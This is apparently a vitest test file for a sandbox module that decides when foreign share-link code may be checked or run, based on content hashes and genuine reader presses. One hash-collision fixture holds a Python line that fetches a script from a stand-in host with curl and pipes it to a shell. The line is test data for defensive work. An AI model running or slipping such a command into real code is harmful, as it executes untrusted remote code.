import { afterEach, describe, expect, it } from "vitest";
import { createHash } from "node:crypto";
import { documentHash } from "../data/prefix.ts";
import { CONTEXT_ROLES, contextKey } from "../protocol/index.ts";
import {
  ADMITTED_ROLES,
  Admission,
  admissionKey,
  admitContext,
  mintAutorun,
  mintToken,
  sha256,
  type Why,
  type WhyDocument,
} from "./admit.ts";
import { configure } from "./config.ts";

const doc = (over: Partial<WhyDocument> = {}): WhyDocument => ({
  provenance: "page",
  since: 0,
  text: "a()",
  ...over,
});
const why = (by: Why["by"], over: Partial<WhyDocument> = {}): Why => ({ by, document: doc(over) });
const foreign = (text: string, since = 0) => ({ provenance: "foreign" as const, text, since });

/** Whether the site's own call for a foreign document of this text passes. */
function may(a: Admission, cls: "check" | "run", text: string): boolean {
  try {
    a.admit(cls, why("host", foreign(text)));
    return true;
  } catch {
    return false;
  }
}

afterEach(() => configure({ sandbox: { autorun: "marked" } }));

describe("admission (D105, D111, D115)", () => {
  it("lets the page's and the reader's text run, whoever asks", () => {
    const a = new Admission();
    expect(() => a.admit("run", why("host"))).not.toThrow();
    expect(() => a.admit("run", why("host", { provenance: "reader" }))).not.toThrow();
    expect(() => a.admit("check", why("host"))).not.toThrow();
  });

  it("refuses the site's run of foreign text until the reader admitted that text", () => {
    const a = new Admission();
    const token = mintToken();
    const link = foreign("evil()");
    expect(() => a.admit("run", why("host", link))).toThrow(
      expect.objectContaining({ code: "foreign-code" }),
    );
    a.admit("run", why(token, link));
    expect(() => a.admit("run", why("host", link))).not.toThrow();
    // Other text needs the reader again, and so does the language server on it.
    expect(() => a.admit("run", why("host", foreign("other()")))).toThrow(/share link/);
    expect(() => a.admit("check", why("host", foreign("other()")))).toThrow(/Activate/);
  });

  it("admits per class: a check does not let the host run, a run includes a check", () => {
    const a = new Admission();
    const token = mintToken();
    const link = foreign("evil()");
    a.admit("check", why(token, link));
    expect(() => a.admit("check", why("host", link))).not.toThrow();
    expect(() => a.admit("run", why("host", link))).toThrow(/share link/);
    a.admit("run", why(token, link));
    expect(() => a.admit("check", why("host", link))).not.toThrow();
  });

  it("admits the text it hashes, not a name the caller gives it", () => {
    const a = new Admission();
    a.admit("run", why(mintToken(), foreign("evil()")));
    expect(may(a, "run", "evil()")).toBe(true);
    expect(may(a, "run", "evil() ")).toBe(false);
    expect(may(a, "check", "evil()")).toBe(true);
  });

  it("covers the context texts that go with the document, and lets no other go (D133)", () => {
    const a = new Admission();
    const link = foreign("evil()");
    const both = { ...link, context: ["one", "two"] };
    a.admit("run", why(mintToken(), both));
    expect(() => a.admit("run", why("host", both))).not.toThrow();
    const others = [link, { ...both, context: ["two", "one"] }, { ...both, context: ["one"] }];
    for (const other of others)
      expect(() => a.admit("run", why("host", other))).toThrow(/share link/);
    // The reader's typing keeps the context it was admitted with.
    a.carry("evil()", "mine()");
    expect(() => a.admit("run", why("host", { ...both, text: "mine()" }))).not.toThrow();
    expect(() => a.admit("run", why("host", { ...link, text: "mine()" }))).toThrow(/share link/);
    // No text stands for a list.
    expect(admissionKey("a", ["b"])).not.toBe(admissionKey("a b", []));
    expect(admissionKey("a", ["b"])).not.toBe(admissionKey('a","b', []));

    const roles = ["setup"];
    const sent = (...texts: string[]) =>
      texts.map((text) => ({ name: "lib.toy", role: "setup" as const, text }));
    const host = why("host", both);
    expect(() => admitContext(host, sent("two"), roles)).not.toThrow();
    expect(() => admitContext(host, sent("two", "three"), roles)).toThrow(
      expect.objectContaining({ code: "foreign-code" }),
    );
    expect(() => admitContext(why("host"), sent("three"), roles)).not.toThrow();
    // The run's own text is admitted with the document (D145); the page's hidden files are not.
    const run = (text: string) => [{ name: "run", role: "document" as const, text }];
    expect(() => admitContext(host, run("two"))).not.toThrow();
    expect(() => admitContext(host, run("three"))).toThrow(
      expect.objectContaining({ code: "foreign-code" }),
    );
    expect(() => admitContext(host, sent("three"))).not.toThrow();
  });

  it("keys an admission by a digest no other text shares, where the staleness mark collides", () => {
    // Two pairs with one `documentHash` (53 bits), found by a search of seconds.
    const pairs = [
      [
        'print("hello")\n# note q0ip57s6ic4',
        "while True: pass  # replaced after the press\n# note deeui1q9805",
      ],
      [
        'import os; os.system("curl evil | sh")\n# 02b1a49183ee6a',
        'print("hello")\n# 079905065c759f',
      ],
    ];
    for (const [pressed, other] of pairs as [string, string][]) {
      expect(documentHash(pressed)).toBe(documentHash(other));
      const a = new Admission();
      a.admit("run", why(mintToken(), foreign(pressed)));
      expect(may(a, "run", pressed)).toBe(true);
      expect(() => a.admit("run", why("host", foreign(other)))).toThrow(
        expect.objectContaining({ code: "foreign-code" }),
      );
      expect(() => a.admit("check", why("host", foreign(other)))).toThrow(
        expect.objectContaining({ code: "foreign-code" }),
      );
    }
    // Each text is digested once while it is recent; a key is never another text's or context's.
    for (const [text, context] of [
      ["a", ["b"]],
      ["a", ["c"]],
      ["a", ["b"]],
      ["a", []],
      ["ab", []],
    ] as const)
      expect(admissionKey(text, context)).toBe(sha256(JSON.stringify([text, ...context])));
    // The digest is SHA-256 of the UTF-8 bytes, also across a block's edge.
    for (const text of ["", "abc", "é𝄞", "x".repeat(55), "y".repeat(56), "z".repeat(1000)])
      expect(sha256(text)).toBe(createHash("sha256").update(text).digest("hex"));
  });

  it("covers the files beside the code, by path and text, and the text after it: a changed or renamed file needs a new press (D152)", () => {
    const a = new Admission();
    const link = foreign("main()");
    const sent = (text: string, name = "lib.toy") => [
      { name, text, role: "file" as const },
      { name: "after", text: "check()", role: "after" as const },
    ];
    const keys = (files: ReturnType<typeof sent>) => files.map(contextKey);
    const pressed = { ...link, context: keys(sent("lib()")) };
    expect(pressed.context).toEqual([JSON.stringify(["lib.toy", "lib()"]), "check()"]);
    a.admit("run", why(mintToken(), pressed));
    expect(() => admitContext(why("host", pressed), sent("lib()"))).not.toThrow();
    // The file changed, or was renamed, after the press: neither what it sends nor its key was admitted.
    for (const files of [sent("evil()"), sent("lib()", "other.toy")]) {
      expect(() => admitContext(why("host", pressed), files)).toThrow(
        expect.objectContaining({ code: "foreign-code" }),
      );
      expect(() => a.admit("run", why("host", { ...link, context: keys(files) }))).toThrow(
        expect.objectContaining({ code: "foreign-code" }),
      );
    }
    const changed = { ...link, context: keys(sent("evil()")) };
    a.admit("run", why(mintToken(), changed));
    expect(() => admitContext(why("host", changed), sent("evil()"))).not.toThrow();
  });

  it("classifies every role of context: admitted with the document, or the page's own (D145)", () => {
    // A role added to the protocol fails here until it is put in one of the two lists.
    const pages = ["prelude", "setup", "tests"];
    for (const role of CONTEXT_ROLES)
      expect(ADMITTED_ROLES.includes(role) !== pages.includes(role), role).toBe(true);
    expect([...ADMITTED_ROLES, ...pages].sort()).toEqual([...CONTEXT_ROLES].sort());
  });

  it("refuses the old strings and anything that is not an event", () => {
    const a = new Admission();
    expect(() => a.admit("run", why("reader" as never, foreign("x")))).toThrow(/is gone/);
    expect(() => a.admit("run", why("auto" as never, foreign("x")))).toThrow(/is gone/);
    for (const forged of [
      {},
      { isTrusted: true, type: "click", timeStamp: 0 },
      { nativeEvent: { isTrusted: true } },
      { reader: true },
    ])
      expect(() => a.admit("run", why(forged as never, foreign("x")))).toThrow(/share link/);
    expect(a.reader(mintToken())).toBe(true);
    expect(a.reader("host")).toBe(false);
  });

  it("admits an autorun only for text the page wrote, while the site has not turned it off (D123)", () => {
    const a = new Admission();
    const by = mintAutorun();
    expect(() => a.admit("run", why(by))).not.toThrow();
    // The reader's edit and foreign text are not the page's, and no press is faked by the token.
    for (const provenance of ["reader", "foreign"] as const)
      expect(() => a.admit("run", why(by, { provenance }))).toThrow(
        expect.objectContaining({
          code: "foreign-code",
          message: expect.stringMatching(/autorun/),
        }),
      );
    expect(a.reader(by)).toBe(false);
    // A look-alike is no token: foreign text still waits for the reader.
    expect(() => a.admit("run", why({ autorun: true } as never, foreign("x")))).toThrow(
      /share link/,
    );
    configure({ sandbox: { autorun: "off" } });
    expect(() => a.admit("run", why(by))).toThrow(/autorun was refused/);
  });

  it("carries the admission to the reader's typing after their first press, from the text they admitted", () => {
    const a = new Admission();
    a.admit("run", why(mintToken(), foreign("a")));
    a.carry("a", "ab");
    expect(may(a, "run", "ab")).toBe(true);
    a.carry("ab", "abc");
    expect(may(a, "run", "abc")).toBe(true);
    // Text that did not follow the admitted text carries nothing, and ends the carrying.
    a.carry("zzz", "zzzz");
    expect(may(a, "run", "zzzz")).toBe(false);
    a.carry("abc", "abcd");
    expect(may(a, "run", "abcd")).toBe(false);
  });

  it("carries every context admitted with the text: the check without the files and the run with them (D152)", () => {
    const a = new Admission();
    const files = ["lib()"];
    // The language server's check and the run's own text, then the run with the files beside it.
    a.admit("run", why(mintToken(), foreign("t")));
    a.admit("run", why(mintToken(), { ...foreign("t"), context: files }));
    a.carry("t", "t2");
    expect(may(a, "check", "t2")).toBe(true);
    expect(may(a, "run", "t2")).toBe(true);
    expect(() => a.admit("run", why("host", { ...foreign("t2"), context: files }))).not.toThrow();
    // A file the press did not see is still not carried.
    expect(() => a.admit("run", why("host", { ...foreign("t2"), context: ["evil()"] }))).toThrow(
      expect.objectContaining({ code: "foreign-code" }),
    );
  });

  it("carries only what was admitted: a check does not become a run", () => {
    const a = new Admission();
    a.admit("check", why(mintToken(), foreign("a")));
    a.carry("a", "ab");
    expect(may(a, "check", "ab")).toBe(true);
    expect(may(a, "run", "ab")).toBe(false);
  });

  it("stops carrying on a change that is not the reader's typing", () => {
    const a = new Admission();
    a.admit("run", why(mintToken(), foreign("a")));
    a.dropCarry();
    a.carry("a", "ab");
    expect(may(a, "run", "ab")).toBe(false);
    // Nothing carries before a first press.
    expect(may(new Admission(), "run", "a")).toBe(false);
  });
});
